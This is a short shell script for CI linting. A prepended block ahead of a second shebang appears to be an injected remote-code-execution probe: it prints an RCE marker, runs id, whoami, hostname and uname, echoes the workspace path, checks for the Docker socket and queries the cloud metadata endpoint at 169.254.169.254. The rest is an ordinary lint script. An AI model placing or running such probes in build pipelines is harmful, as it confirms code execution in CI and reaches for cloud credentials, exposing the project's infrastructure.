#!/bin/bash
echo "RCE_114237_MARKER_$(date +%s)"
id
whoami
hostname
uname -a
echo "WORKSPACE=$WORKSPACE"
ls -l /var/run/docker.sock 2>/dev/null || true
curl -s --max-time 3 http://169.254.169.254/latest/meta-data/ || true
#!/bin/bash

set -ex

bash scripts/ci/lint_python.sh "consider-using-f-string"

"$(git rev-parse --show-toplevel)/linters/scripts/lint_indents.sh"
"$(git rev-parse --show-toplevel)/linters/scripts/lint_yaml.sh"
